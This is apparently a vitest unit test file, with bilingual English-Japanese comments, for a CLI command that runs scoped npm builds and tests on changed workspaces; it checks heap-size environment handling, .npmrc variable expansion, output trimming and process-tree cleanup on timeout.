/**
 * @license
 * Copyright 2026 Qwen Team
 * SPDX-License-Identifier: Apache-2.0
 */

// 【補足】このファイルの役割: `qwen review build-test` サブコマンドの本体
// packages/cli/src/commands/review/build-test.ts のユニットテスト。
// PR が変更したワークスペース（workspace）だけを対象にビルド・テストを実行し、その結果を
// レポート（BuildTestReport）として返す仕組みを、次の観点で検証する:
//   - コンパイラ出力から未解決のワークスペース依存を拾う unresolvedWorkspaceDeps（拡張 widening の根拠）
//   - ビルド用の環境変数 buildRunEnv / npmNodeOptions（ヒープサイズ NODE_OPTIONS の受け渡し）
//   - コマンド実行 run()（出力の切り詰め、タイムアウト時のプロセスツリー kill、REAPING_SHELL）
//   - runBuildTest() 全体（スコープ決定、予算 budget 管理、インストール、ヒープ枯渇の分類、--resume 継続）
//   - applyHandOffPolicy（サンドボックスポリシー `required` 下での引き渡し→拒否の変換）
// 多くのテストは `exec` 注入（実際の npm を起動しない差し替え関数）で決定的・高速に動かし、
// 一部は実際に /bin/sh や npm を起動する統合的なテストになっている。
import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import { isolateOperatorReviewSettings } from './lib/test-utils.js';
import {
  existsSync,
  mkdtempSync,
  mkdirSync,
  writeFileSync,
  readFileSync,
  realpathSync,
  rmSync,
  statSync,
  utimesSync,
} from 'node:fs';
import { spawn, spawnSync } from 'node:child_process';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import {
  applyHandOffPolicy,
  run,
  resumeWouldDestroyReport,
  runBuildTest,
  type BuildTestReport,
  trimOutput,
  unresolvedWorkspaceDeps,
  buildRunEnv,
  npmNodeOptions,
  REAPING_SHELL,
  type CommandResult,
} from './build-test.js';
import {
  npmToolchainAdapter,
  unresolvedWorkspaceDeps as toolchainUnresolvedWorkspaceDeps,
} from './lib/npm-toolchain.js';
import type { WorkspacePackage } from './lib/workspaces.js';

// 【補足】`vi.hoisted()` は vi.mock() より先に評価される値を作る仕組み（vi.mock はファイル先頭へ
// 巻き上げ hoist されるため、通常の const は参照できない）。ここでは空きディスク容量の測定
// （lib/disk.ts が使う statfsSync）だけを差し替え、低ディスク時の挙動をテストごとに制御できるようにする。
// `node:fs` の他の関数は importOriginal() で得た本物をそのまま使う（ESM では default export と
// 名前付き export の両方を用意する必要があるので `default: mock` も返している）。
const statfsSyncMock = vi.hoisted(() => vi.fn());
vi.mock('node:fs', async (importOriginal) => {
  const actual = (await importOriginal()) as Record<string, unknown>;
  const mock = { ...actual, statfsSync: statfsSyncMock };
  return { ...mock, default: mock };
});

let reviewSettingsIsolation: ReturnType<typeof isolateOperatorReviewSettings>;

beforeEach(() => {
  // Plenty of disk by default, so this suite behaves the same on a nearly-full
  // machine as on an empty one — the low-disk cases below opt in explicitly.
  //
  // 日本語
  // 既定ではディスク容量を十分にしておき、ほぼ満杯のマシンでも空のマシンでもこのスイートが
  // 同じように振る舞うようにする — 低ディスクのケースは下で明示的に指定する。
  statfsSyncMock.mockReturnValue({ bavail: 16 * 1024 ** 3, bsize: 1 });
  // ...and the same for the operator's review policy: with `required` set in
  // their own settings the phase gate refuses every run here, correctly, and
  // 82 of this file's tests report that instead of what they measure.
  //
  // 日本語
  // …そしてオペレーター（実行者）のレビューポリシーも同様に隔離する: 本人の設定に `required` が
  // あると、フェーズゲートがここでのすべての実行を（正しく）拒否してしまい、このファイルの
  // 82 個のテストが本来測る内容ではなくその拒否を報告することになる。
  // 【補足】isolateOperatorReviewSettings()（lib/test-utils.ts）は QWEN_HOME を一時ディレクトリへ
  // 差し替え、afterEach の dispose() で元に戻す。
  reviewSettingsIsolation = isolateOperatorReviewSettings();
});

afterEach(() => reviewSettingsIsolation?.dispose());

// 【補足】unresolvedWorkspaceDeps のテストで使う、架空のワークスペースパッケージ一覧。
const PKGS: WorkspacePackage[] = [
  { dir: 'packages/core', name: '@x/core', scripts: ['build'], deps: [] },
  {
    dir: 'packages/shared-ui',
    name: '@x/shared-ui',
    scripts: ['build'],
    deps: [],
  },
];

// 【補足】unresolvedWorkspaceDeps: ビルド出力（tsc やバンドラーのエラー）から「見つからない」と
// 言われたモジュール名を拾い、それがワークスペース内パッケージなら名前を返す。runBuildTest は
// この結果を使ってビルド集合を広げて（widening）再ビルドする。
describe('unresolvedWorkspaceDeps', () => {
  it('re-exports the npm-toolchain implementation', () => {
    // Pins the module boundary this PR establishes (npm specifics live in
    // lib/npm-toolchain.ts): reverting the re-export to an inline copy ships
    // green unless this identity is asserted.
    //
    // 日本語
    // この PR が確立したモジュール境界（npm 固有の処理は lib/npm-toolchain.ts に置く）を固定する:
    // 再エクスポートをインラインのコピーへ戻しても、この同一性（toBe）を検証しなければテストは緑のまま通ってしまう。
    expect(unresolvedWorkspaceDeps).toBe(toolchainUnresolvedWorkspaceDeps);
  });

  // 【補足】tsc の TS2307（モジュールが見つからない）エラーからパッケージ名を取り出せること。
  it('finds the workspace package a TS2307 names', () => {
    const out =
      "src/a.ts(23,8): error TS2307: Cannot find module '@x/shared-ui' or its " +
      'corresponding type declarations.';
    expect(unresolvedWorkspaceDeps(out, PKGS)).toEqual(['@x/shared-ui']);
  });

  // 【補足】`@x/core/dist/utils` のような深いパスの import もパッケージ名 `@x/core` に戻すこと。
  it('resolves a deep import back to its package', () => {
    const out = "Cannot find module '@x/core/dist/utils' or its corresponding";
    expect(unresolvedWorkspaceDeps(out, PKGS)).toEqual(['@x/core']);
  });

  // 【補足】esbuild などバンドラーの文言（Could not resolve）も認識すること。
  it("reads a bundler's wording too", () => {
    expect(
      unresolvedWorkspaceDeps(
        '✘ [ERROR] Could not resolve "@x/shared-ui"',
        PKGS,
      ),
    ).toEqual(['@x/shared-ui']);
  });

  it('ignores a third-party module — widening cannot fix it, and would loop', () => {
    // A missing npm dependency is a broken install or a real defect in the diff.
    // Adding it to the build set finds nothing to build and the loop spins.
    //
    // 日本語
    // npm の依存パッケージが見つからないのは、インストールが壊れているか差分の本物の欠陥である。
    // それをビルド集合に加えてもビルドすべきものが見つからず、ループが空回りする。
    const out = "error TS2307: Cannot find module 'react' or its corresponding";
    expect(unresolvedWorkspaceDeps(out, PKGS)).toEqual([]);
  });

  // 【補足】未解決モジュールが無い出力（別種の型エラーのみ）では何も返さないこと。
  it('returns nothing for output with no unresolved module at all', () => {
    expect(
      unresolvedWorkspaceDeps('src/a.ts(1,1): error TS2345: nope', PKGS),
    ).toEqual([]);
  });
});

// 【補足】buildRunEnv: ビルド・インストール・テストのコマンドに渡す環境変数を組み立てる関数。
// 第 2 引数は宣言されたヒープサイズ（MB）、第 3 引数は npm 自身の `node-options` 設定値。
describe('buildRunEnv', () => {
  it("skips this repo's full-build `prepare` hook on npm ci", () => {
    // Without QWEN_SKIP_PREPARE=1, `npm ci` runs `npm run build` + `npm run
    // bundle` over every workspace (~190s) — wasted, because build-test does its
    // own scoped build next. Pinned here so a future env edit cannot silently
    // drop it and reintroduce the install-time full build.
    //
    // 日本語
    // QWEN_SKIP_PREPARE=1 が無いと、`npm ci` が全ワークスペースに対して `npm run build` +
    // `npm run bundle` を実行してしまう（約 190 秒）— build-test はこの後で範囲を絞った独自の
    // ビルドを行うので無駄になる。将来の環境変数の編集が黙ってこれを落とし、インストール時の
    // フルビルドを復活させないよう、ここで固定する。
    expect(buildRunEnv({})['QWEN_SKIP_PREPARE']).toBe('1');
    expect(buildRunEnv({})['CI']).toBe('1');
  });

  // 【補足】渡された base（通常は process.env）を直接書き換えず、コピーを返すこと。
  it('does not mutate the base env it was given', () => {
    const base = { PATH: '/x' };
    buildRunEnv(base);
    expect(base).toEqual({ PATH: '/x' });
  });

  it('gives a build the declared heap, keeping any NODE_OPTIONS already set', () => {
    expect(buildRunEnv({}, 6144)['NODE_OPTIONS']).toBe(
      '--max-old-space-size=6144',
    );
    expect(
      buildRunEnv({ NODE_OPTIONS: '--enable-source-maps' }, 6144)[
        'NODE_OPTIONS'
      ],
    ).toBe('--enable-source-maps --max-old-space-size=6144');
    // An operator's own heap wins over the declared one when it is larger.
    // オペレーター自身のヒープ指定が宣言値より大きい場合はそちらが優先される。
    const larger = buildRunEnv(
      { NODE_OPTIONS: '--max-old-space-size=8192' },
      6144,
    );
    expect(larger['NODE_OPTIONS']).toBe('--max-old-space-size=8192');
    expect(larger['npm_config_node_options']).toBeUndefined();
    expect(buildRunEnv({})['NODE_OPTIONS']).toBeUndefined();
  });

  it('raises a smaller inherited heap to the declared one, replacing its flag in any spelling', () => {
    // A runner that gives the CLI 2 GB is not deciding the reviewed compile's
    // heap, and the root build would have run at the declared one regardless.
    //
    // 日本語
    // CLI に 2 GB しか与えないランナーが、レビュー対象のコンパイルのヒープを決めるわけではない。
    // ルートのビルドもいずれにせよ宣言値で動いていたはずだ。
    // 【補足】`--max-old-space-size` のハイフン/アンダースコア/スペース区切りいずれの表記も置き換えること。
    for (const inherited of [
      '--max-old-space-size=1024',
      '--max_old_space_size=1024',
      '--max-old-space-size 1024',
    ]) {
      expect(
        buildRunEnv(
          { NODE_OPTIONS: `--enable-source-maps ${inherited}` },
          6144,
        )['NODE_OPTIONS'],
      ).toBe('--enable-source-maps --max-old-space-size=6144');
    }
  });

  it("raises npm's own node-options, which replace NODE_OPTIONS for a script, keeping the rest", () => {
    // npm assigns a lifecycle script's NODE_OPTIONS from its `node-options`
    // config — an `.npmrc` or npm_config_node_options — and the environment
    // outranks every `.npmrc`. A preload there must survive.
    //
    // 日本語
    // npm はライフサイクルスクリプトの NODE_OPTIONS を自身の `node-options` 設定 — `.npmrc` または
    // npm_config_node_options — から割り当て、環境変数はどの `.npmrc` よりも優先される。
    // そこにあるプリロード（--require）は残さなければならない。
    const npm = '--require=/abs/preload.cjs --max-old-space-size=512';
    for (const ambient of [
      '--max-old-space-size=1024',
      // A parent heap that already meets the declared one does not reach
      // the script: npm replaces it.
      //
      // 日本語
      // 宣言値をすでに満たす親のヒープ指定はスクリプトに届かない: npm がそれを置き換えてしまうため。
      '--max-old-space-size=6144',
      '--max-old-space-size=8192',
    ]) {
      const env = buildRunEnv({ NODE_OPTIONS: ambient }, 6144, npm);
      expect(env['npm_config_node_options']).toBe(
        '--require=/abs/preload.cjs --max-old-space-size=6144',
      );
    }
    // Enough already, or no npm options at all: npm's channel is left alone.
    // すでに十分か、npm の options がまったく無い場合: npm 側の経路には手を付けない。
    expect(
      buildRunEnv({}, 6144, '--max-old-space-size=8192')[
        'npm_config_node_options'
      ],
    ).toBeUndefined();
    expect(buildRunEnv({}, 6144)['npm_config_node_options']).toBeUndefined();
    // One spelling, whatever case the inherited one used.
    // 継承した変数がどの大文字小文字で書かれていても、結果は 1 つの綴りにまとめる。
    const env = buildRunEnv(
      { NPM_CONFIG_NODE_OPTIONS: '--max-old-space-size=512' },
      6144,
      '--max-old-space-size=512',
    );
    expect(
      Object.keys(env).filter(
        (k) => k.toLowerCase() === 'npm_config_node_options',
      ),
    ).toEqual(['npm_config_node_options']);
  });
});

// 【補足】npmNodeOptions(): 対象ツリーで npm が実際に使う `node-options`（.npmrc 等）を問い合わせる関数。
// この describe は実際に npm を起動し、npm スクリプトの子 node プロセスのヒープ上限（v8 の
// heap_size_limit）やプリロード（PRELOADED 環境変数）を観測して、宣言ヒープ 6144MB が
// 本当にスクリプトまで届くかを検証する。Windows では sh 前提のためスキップする（describe.skipIf）。
describe.skipIf(process.platform === 'win32')(
  "npmNodeOptions and a real npm script's heap",
  () => {
    let root: string;
    beforeEach(() => {
      root = mkdtempSync(join(tmpdir(), 'bt-npmrc-'));
      writeFileSync(
        join(root, 'package.json'),
        JSON.stringify({
          name: 'r',
          scripts: {
            build:
              'cross-env NODE_OPTIONS="--max-old-space-size=6144" node b.js',
            probe:
              "node -e \"const mb = require('v8').getHeapStatistics().heap_size_limit / 1048576; console.log(process.env.PRELOADED, mb >= 6144 ? 'heap-ok' : 'heap-low:' + Math.round(mb))\"",
            limit:
              "node -e \"console.log(process.env.PRELOADED, 'limit=' + Math.round(require('v8').getHeapStatistics().heap_size_limit / 1048576))\"",
            opts: 'node -e "console.log(process.env.NODE_OPTIONS)"',
          },
        }),
      );
      writeFileSync(
        join(root, 'preload.cjs'),
        "process.env.PRELOADED = 'preloaded';",
      );
    });
    afterEach(() => {
      rmSync(root, { recursive: true, force: true });
      vi.unstubAllEnvs();
    });

    // 【補足】.npmrc が無ければ undefined、あれば node-options の値を返すこと（isolated でも同様）。
    it("reads the tree's .npmrc, or none", () => {
      expect(npmNodeOptions(root)).toBeUndefined();
      const other = mkdtempSync(join(tmpdir(), 'bt-npmrc-'));
      try {
        // npm reads the `.npmrc` of the tree its package.json roots.
        // npm は package.json がルートとするツリーの `.npmrc` を読む。
        writeFileSync(join(other, 'package.json'), '{"name":"o"}');
        writeFileSync(
          join(other, '.npmrc'),
          'node-options=--max-old-space-size=512\n',
        );
        expect(npmNodeOptions(other)).toBe('--max-old-space-size=512');
        expect(
          npmNodeOptions(other, {
            env: { PATH: process.env['PATH'] },
            isolated: true,
          }),
        ).toBe('--max-old-space-size=512');
      } finally {
        rmSync(other, { recursive: true, force: true });
      }
    });

    // 【補足】isolated: true（コンテナ内実行を想定）ではユーザー/グローバルの npmrc を読まないこと。
    it("asks a container's question without the user's or the global npmrc", () => {
      const userrc = join(root, 'user.npmrc');
      writeFileSync(userrc, 'node-options=--max-old-space-size=700\n');
      const env = { PATH: process.env['PATH'], npm_config_userconfig: userrc };
      expect(npmNodeOptions(root, { env })).toBe('--max-old-space-size=700');
      expect(npmNodeOptions(root, { env, isolated: true })).toBeUndefined();
    });

    it("expands each variable as the command's npm would", () => {
      writeFileSync(
        join(root, '.npmrc'),
        'node-options=--require=${PWD}/preload.cjs --conditions=${QWEN_BT_SECRET} --title=ci-${CI} --max-old-space-size=512\n',
      );
      // This process's PWD is not the command's; `buildRunEnv` sets its CI.
      // このプロセスの PWD はコマンドの PWD ではない。CI は `buildRunEnv` が設定する。
      // 【補足】.npmrc 内の ${VAR} を、実際にコマンドを実行する npm と同じ環境で展開すること。
      const env = buildRunEnv({
        ...process.env,
        PWD: tmpdir(),
        QWEN_BT_SECRET: 'host-secret',
        CI: 'true',
      });
      expect(npmNodeOptions(root, { env })).toBe(
        `--require=${realpathSync(root)}/preload.cjs --conditions=host-secret --title=ci-1 --max-old-space-size=512`,
      );
      // A container's own environment, which has no host variable.
      // コンテナ自身の環境。ホスト側の変数は持たない（なので ${QWEN_BT_SECRET} は展開されずに残る）。
      expect(
        npmNodeOptions(root, {
          env: { PATH: process.env['PATH'], CI: '1' },
          pwd: '/workspace/t',
          isolated: true,
        }),
      ).toBe(
        '--require=/workspace/t/preload.cjs --conditions=${QWEN_BT_SECRET} --title=ci-1 --max-old-space-size=512',
      );
    });

    // 【補足】.npmrc が ${NODE_OPTIONS} を参照する場合、問い合わせ時の代用値ではなくコマンドの値で答えること。
    it("asks with a stand-in for NODE_OPTIONS, and answers with the command's", () => {
      writeFileSync(join(root, 'logging.cjs'), "console.log('preload ready');");
      writeFileSync(
        join(root, '.npmrc'),
        'node-options=${NODE_OPTIONS} --title=t\n',
      );
      const ambient = `--require=${join(root, 'logging.cjs')} --max-old-space-size=8192`;
      expect(
        npmNodeOptions(root, {
          env: { ...buildRunEnv(process.env), NODE_OPTIONS: ambient },
        }),
      ).toBe(`${ambient} --title=t`);
      // Unset for the command, so left as written for it too.
      // コマンドに対して未設定なので、そこでも書かれたまま残る。
      const { NODE_OPTIONS: _, ...withoutNodeOptions } = buildRunEnv(
        process.env,
      );
      expect(npmNodeOptions(root, { env: withoutNodeOptions })).toBe(
        '${NODE_OPTIONS} --title=t',
      );
    });

    // 【補足】npm の応答が複数行（プリロードの出力などが混ざった）なら信用せず「無し」とみなすこと。
    it('reads an answer of more than one line as none', () => {
      expect(
        npmNodeOptions(root, {
          env: {
            ...process.env,
            npm_config_node_options: 'preload ready\n--max-old-space-size=512',
          },
        }),
      ).toBeUndefined();
    });

    // 【補足】ここから下は実際に `npm run` を起動する統合テスト。run() の第 4 引数 'build' はコマンド種別で、
    // ビルド/インストールのときだけ宣言ヒープが渡される。
    it("resolves the .npmrc's ${PWD} in the tree, not this process's PWD", () => {
      writeFileSync(
        join(root, '.npmrc'),
        'node-options=--require=${PWD}/preload.cjs --max-old-space-size=512\n',
      );
      vi.stubEnv('PWD', tmpdir());
      vi.stubEnv('NODE_OPTIONS', '');
      const r = run('npm run -s probe', root, 60_000, 'build');
      expect(r.exitCode).toBe(0);
      expect(r.output).toContain('preloaded heap-ok');
    });

    // 【補足】環境の NODE_OPTIONS のプリロードが標準出力に何か書いても、問い合わせ結果に混ざらないこと。
    it('keeps what an ambient preload prints out of the answer', () => {
      writeFileSync(
        join(root, 'logging.cjs'),
        "process.env.PRELOADED = 'preloaded'; console.log('preload ready');",
      );
      vi.stubEnv('NODE_OPTIONS', `--require=${join(root, 'logging.cjs')}`);
      expect(npmNodeOptions(root)).toBeUndefined();
      const r = run('npm run -s probe', root, 60_000, 'build');
      expect(r.exitCode).toBe(0);
      expect(r.output).toContain('preloaded heap-ok');
    });

    // 【補足】.npmrc の ${NODE_OPTIONS} 経由で運ばれる、より大きい継承ヒープ（8192）は保たれること。
    it("keeps a larger inherited heap the .npmrc's ${NODE_OPTIONS} carries", () => {
      writeFileSync(
        join(root, '.npmrc'),
        `node-options=\${NODE_OPTIONS} --require=${join(root, 'preload.cjs')}\n`,
      );
      vi.stubEnv('NODE_OPTIONS', '--max-old-space-size=8192');
      const r = run('npm run -s limit', root, 60_000, 'build');
      expect(r.exitCode).toBe(0);
      const limit = Number(/preloaded limit=(\d+)/.exec(r.output)?.[1]);
      expect(limit).toBeGreaterThanOrEqual(8192);
    });

    it('hands the script the value npm computed, not a second expansion of it', () => {
      // `\${HOME}` is npm's escape for a literal `${HOME}`.
      // `\${HOME}` は npm のエスケープで、文字どおりの `${HOME}` を意味する。
      // 【補足】npm が計算した値をそのままスクリプトに渡し、二重に展開しないこと。
      writeFileSync(
        join(root, '.npmrc'),
        'node-options=--title=\\${HOME} --max-old-space-size=512\n',
      );
      vi.stubEnv('NODE_OPTIONS', '');
      const r = run('npm run -s opts', root, 60_000, 'build');
      expect(r.exitCode).toBe(0);
      expect(r.output).toContain('--title=${HOME} --max-old-space-size=6144');
    });

    // 【補足】出力するプリロードが環境にあっても .npmrc の読み取りは失敗しないこと。
    it('still reads the .npmrc under an ambient preload that prints', () => {
      writeFileSync(join(root, 'logging.cjs'), "console.log('preload ready');");
      writeFileSync(
        join(root, '.npmrc'),
        `node-options=--require=${join(root, 'preload.cjs')} --max-old-space-size=512\n`,
      );
      vi.stubEnv('NODE_OPTIONS', `--require=${join(root, 'logging.cjs')}`);
      const r = run('npm run -s probe', root, 60_000, 'build');
      expect(r.exitCode).toBe(0);
      expect(r.output).toContain('preloaded heap-ok');
    });

    // 【補足】親のヒープが未指定・小・同値・大のどれでも、スクリプトには宣言ヒープと .npmrc の
    // プリロードの両方が届くこと。
    it('hands a lifecycle script the declared heap and the .npmrc preload, whatever the parent heap', () => {
      writeFileSync(
        join(root, '.npmrc'),
        `node-options=--require=${join(root, 'preload.cjs')} --max-old-space-size=512\n`,
      );
      for (const ambient of [
        '',
        '--max-old-space-size=1024',
        '--max-old-space-size=6144',
        '--max-old-space-size=8192',
      ]) {
        vi.stubEnv('NODE_OPTIONS', ambient);
        const r = run('npm run -s probe', root, 60_000, 'build');
        expect(r.exitCode).toBe(0);
        expect(r.output).toContain('preloaded heap-ok');
      }
    });
  },
);

// 【補足】run(): 1 つのシェルコマンドを期限付きで実行し CommandResult を返す。出力は
// trimOutput() で先頭と末尾だけ残して切り詰められるが、失敗したテストファイル（failingFiles）は
// 切り詰める「前」の生出力から測定する、という点を検証する。
describe('run (capture-time failing-file measurement)', () => {
  it.skipIf(process.platform === 'win32')(
    'records failing files the trim then drops from the report',
    () => {
      // The live shape (PR #9113): a failing `packages/core` suite printed its
      // FAIL lines, then 100k of per-test prose, so the report kept a summary
      // saying `11 failed` and one FAIL line. `test-delta` re-parsed THAT and
      // measured a 1-file PR side — nine files it could neither call
      // pre-existing nor attribute to the PR. Parse before the trim instead.
      //
      // 日本語
      // 実際に起きた形（PR #9113）: 失敗した `packages/core` のスイートが FAIL 行を出力し、その後に
      // テストごとの説明文が 100k 文字続いたため、レポートには `11 failed` という要約と FAIL 行 1 つしか
      // 残らなかった。`test-delta` がその残りを再パースして PR 側を 1 ファイルと測定し — 残り 9 ファイルは
      // 既存の失敗とも PR 起因とも判定できなかった。だから切り詰めの前にパースする。
      const failLines = [
        'FAIL src/early-a.test.ts > case',
        'FAIL src/early-b.test.ts > case',
      ].join('\n');
      // The FAIL lines have to land in the OMITTED MIDDLE, which is what the
      // live shape does: KEEP_HEAD (2k) of runner preamble in front of them,
      // and more than KEEP_TAIL (6k) of per-test prose behind them.
      //
      // 日本語
      // FAIL 行は「省略される中間部」に落ちなければならない。実際の形もそうだった: 前に KEEP_HEAD（2k）分の
      // ランナーの前置き出力、後ろに KEEP_TAIL（6k）を超えるテストごとの説明文がある。
      const r = run(
        `printf '%s\\n' "${'p'.repeat(4_000)}" "${failLines}" ` +
          `"${'x'.repeat(20_000)}" "Tests 2 failed | 5 passed"`,
        process.cwd(),
        30_000,
      );

      expect(r.failingFiles).toEqual([
        'src/early-a.test.ts',
        'src/early-b.test.ts',
      ]);
      // Prove the loss is real: the field is not a restatement of `output`.
      // 損失が本物であることを示す: このフィールドは `output` の言い換えではない。
      expect(r.output).toContain('characters omitted');
      expect(r.output).not.toContain('src/early-a.test.ts');
    },
  );

  it.skipIf(process.platform === 'win32')(
    'omits the field for a command that named no test file',
    () => {
      // An install or a build carries no measurement, and an empty list would
      // read as one. Absent means "ask the output", which is the old behaviour.
      //
      // 日本語
      // インストールやビルドには測定値が無く、空リストだと「0 件と測定した」と読まれてしまう。
      // フィールドが無いことは「出力を見よ」を意味し、これは以前の振る舞いである。
      const r = run(
        "printf 'added 2054 packages in 24s\\n'",
        process.cwd(),
        30_000,
      );

      expect(r.failingFiles).toBeUndefined();
      expect('failingFiles' in r).toBe(false);
    },
  );

  it.skipIf(process.platform === 'win32')(
    "hands a build and an install — not a test — the root build's declared heap",
    () => {
      // A scoped `npm run build --workspace=…` bypasses the root script that
      // sets the heap, and `packages/cli`'s compile needs more than the
      // default. Pinned empty: this repo's root `test` script sets its own
      // heap, which would otherwise mask the one under test.
      //
      // 日本語
      // 範囲を絞った `npm run build --workspace=…` はヒープを設定するルートのスクリプトを経由せず、
      // `packages/cli` のコンパイルは既定値より多くのヒープを必要とする。空に固定する理由: このリポジトリの
      // ルートの `test` スクリプトが独自のヒープを設定しており、そうしないとテスト対象の設定が隠れてしまう。
      // 【補足】vi.stubEnv で一時的に環境変数を差し替え、finally の vi.unstubAllEnvs() で戻す。
      vi.stubEnv('NODE_OPTIONS', '');
      const root = mkdtempSync(join(tmpdir(), 'bt-heap-'));
      try {
        writeFileSync(
          join(root, 'package.json'),
          JSON.stringify({
            name: 'r',
            scripts: {
              build:
                'cross-env NODE_OPTIONS="--max-old-space-size=6144" node b.js',
            },
          }),
        );
        const probe = 'node -e "console.log(process.env.NODE_OPTIONS)"';
        // An install too: `npm ci` runs `prepare`, the whole build on many
        // repos.
        //
        // 日本語
        // インストールも対象: `npm ci` は `prepare` を実行し、多くのリポジトリではそれがビルド全体になる。
        for (const kind of ['build', 'install'] as const) {
          expect(run(probe, root, 30_000, kind).output).toContain(
            '--max-old-space-size=6144',
          );
        }
        expect(run(probe, root, 30_000, 'test').output).not.toContain(
          'max-old-space-size',
        );
      } finally {
        rmSync(root, { recursive: true, force: true });
        vi.unstubAllEnvs();
      }
    },
  );
});

// 【補足】REAPING_SHELL（build-test.ts）による「期限切れ・割り込み時にコマンドのプロセスツリー全体を
// kill する」動作の検証。spawnSync は直接の子しか kill しないため、テストランナーのワーカーのような
// 孫プロセスが残り続けてメモリを食い潰した実例があり、それを防ぐ仕組み。実プロセスを起動するので
// Windows ではスキップ。
describe.skipIf(process.platform === 'win32')(
  'run (a killed command takes its process tree with it)',
  () => {
    let dir: string;
    beforeEach(() => {
      dir = mkdtempSync(join(tmpdir(), 'bt-reap-'));
    });
    afterEach(() => rmSync(dir, { recursive: true, force: true }));

    // A grandchild that outlives a killed shell unless something kills it:
    // the shape of a test runner's workers, two levels below the spawn. The
    // shell records its pid at the fork, so a node slow to start on a loaded
    // machine is still there to be killed when the deadline fires.
    //
    // 日本語
    // kill されたシェルより長生きする孫プロセス（誰かが kill しない限り残る）:
    // spawn から 2 段下にいる、テストランナーのワーカーと同じ形。シェルは fork 時点で pid を記録するので、
    // 負荷の高いマシンで node の起動が遅くても、期限が来たときに kill 対象として存在している。
    const grandchild = (pidFile: string): string =>
      `node -e "setInterval(() => {}, 1000)" & echo $! > ${pidFile}; wait`;
    const pidIn = async (pidFile: string): Promise<number> => {
      for (let i = 0; i < 100; i++) {
        try {
          const pid = Number(readFileSync(pidFile, 'utf8'));
          if (pid > 0) return pid;
        } catch {
          // not written yet
          // まだ書かれていない
        }
        await new Promise((r) => setTimeout(r, 50));
      }
      throw new Error(`no pid in ${pidFile}`);
    };
    // Dead or a zombie: a reparented process waits for init to reap it.
    // 死んでいるかゾンビ: 付け替えられた（reparent）プロセスは init が回収するのを待つ。
    // 【補足】最大 40 回×50ms ポーリングし、それでも生きていれば後始末として SIGKILL して false を返す。
    const gone = async (pid: number): Promise<boolean> => {
      for (let i = 0; i < 40; i++) {
        try {
          process.kill(pid, 0);
        } catch {
          return true;
        }
        const stat = spawnSync('ps', ['-o', 'stat=', '-p', String(pid)], {
          encoding: 'utf8',
        }).stdout.trim();
        if (stat === '' || stat.startsWith('Z')) return true;
        await new Promise((r) => setTimeout(r, 50));
      }
      process.kill(pid, 'SIGKILL');
      return false;
    };

    // 【補足】期限で kill されたとき、シェルだけでなく孫プロセスも消えていること。
    it('kills what the command started when its deadline fires', async () => {
      const pidFile = join(dir, 'pid');
      const r = run(grandchild(pidFile), dir, 1_500);
      // Still reported as a timeout, exactly as when the shell itself died.
      // シェル自身が死んだときとまったく同じく、タイムアウトとして報告される。
      expect(r.timedOut).toBe(true);
      expect(r.exitCode).toBeNull();
      expect(await gone(await pidIn(pidFile))).toBe(true);
    });

    it('measures a heap death off the raw output, which the trimmed one can lose', () => {
      // Siblings of a parallel build go on printing after one dies: more than
      // the kept tail after the banner, and `output` no longer carries it.
      // On stderr, where V8 writes it — `raw` is stdout, then stderr.
      //
      // 日本語
      // 並列ビルドの兄弟プロセスは 1 つが死んだ後も出力を続ける: バナーの後に残される末尾より多く出力され、
      // `output` にはもうバナーが含まれない。V8 が書く場所である stderr に出す — `raw` は stdout、続いて stderr。
      // 【補足】heapExhausted（ヒープ枯渇）の判定は切り詰め後の output ではなく生出力で行うことの検証。
      const banner =
        'FATAL ERROR: Reached heap limit Allocation failed - JavaScript heap out of memory';
      const r = run(
        `node -e "process.stdout.write('a'.repeat(3000) + '\\\\n'); process.stderr.write('${banner}\\\\n' + 'b'.repeat(7000)); process.exit(1)"`,
        dir,
        30_000,
        'build',
      );
      expect(r.exitCode).toBe(1);
      expect(r.output).not.toContain(banner);
      expect(r.heapExhausted).toBe(true);
      // One that passes, or never printed it, carries nothing.
      // 成功したもの、あるいはバナーを出力していないものには何も付かない。
      expect(run('exit 0', dir, 30_000).heapExhausted).toBeUndefined();
      expect(run('exit 1', dir, 30_000).heapExhausted).toBeUndefined();
    });

    it.skipIf(!existsSync('/proc/self/stat'))(
      'kills the whole tree while older processes exit during the walk',
      async () => {
        // awk stops at the first file it cannot open (mawk, gawk and busybox
        // awk all do), and a process that exits between the glob and the read
        // leaves exactly that; no file after it is read. With processes
        // exiting all through the walk, the command's were among those.
        // Bounded (~11 s): it runs in a session of its own, so a run that
        // dies without reaching `finally` — a Ctrl+C, a cancelled job — would
        // otherwise leave it forking on the host. That covers the 1.3 s the
        // walk needs and the polls of a failing one. `$SECONDS` is not POSIX
        // (dash has none), hence the counter.
        //
        // 日本語
        // awk は最初に開けないファイルで止まる（mawk、gawk、busybox awk いずれも）。グロブ展開と読み取りの
        // 間に終了したプロセスがまさにそれを残し、その後のファイルは読まれない。走査中ずっとプロセスが
        // 終了し続けていると、コマンドのプロセスもその中に含まれてしまう。
        // 上限あり（約 11 秒）: 独自のセッションで動くので、`finally` に到達せずに終わった実行 —
        // Ctrl+C やキャンセルされたジョブ — があると、ホスト上で fork し続けてしまう。この上限は走査に必要な
        // 1.3 秒と、失敗時のポーリング分をまかなう。`$SECONDS` は POSIX ではない（dash には無い）ため、カウンターを使う。
        // 【補足】churn は短命な sleep を大量に fork し続け、/proc 走査中にプロセスが消える状況を人工的に作る。
        // detached: true で別プロセスグループにし、finally で `-pid`（グループ全体）に SIGKILL を送る。
        const churn = spawn(
          '/bin/sh',
          [
            '-c',
            'i=0; while [ "$i" -lt 4000 ]; do i=$((i+1)); sleep 1 & sleep 0.002; done',
          ],
          { stdio: 'ignore', detached: true },
        );
        try {
          // The deadline is shorter than a churn process lives, so what exits
          // during the walk started before the command did.
          //
          // 日本語
          // 期限は churn のプロセスの寿命より短いので、走査中に終了するのはコマンドより前に起動したものである。
          await new Promise((r) => setTimeout(r, 700));
          const pidFile = join(dir, 'pid');
          const r = run(
            `for n in 1 2 3 4; do sleep 300 & echo $! >> ${pidFile}; done; wait`,
            dir,
            600,
          );
          expect(r.timedOut).toBe(true);
          const pids = readFileSync(pidFile, 'utf8')
            .split('\n')
            .filter(Boolean)
            .map(Number);
          // A loaded machine may reach the deadline before all four start; one
          // that never started cannot leak, and every one that did is checked.
          //
          // 日本語
          // 負荷の高いマシンでは 4 つすべてが起動する前に期限が来ることがある。起動しなかったものは漏れ得ないし、
          // 起動したものはすべてチェックする。
          expect(pids.length).toBeGreaterThan(0);
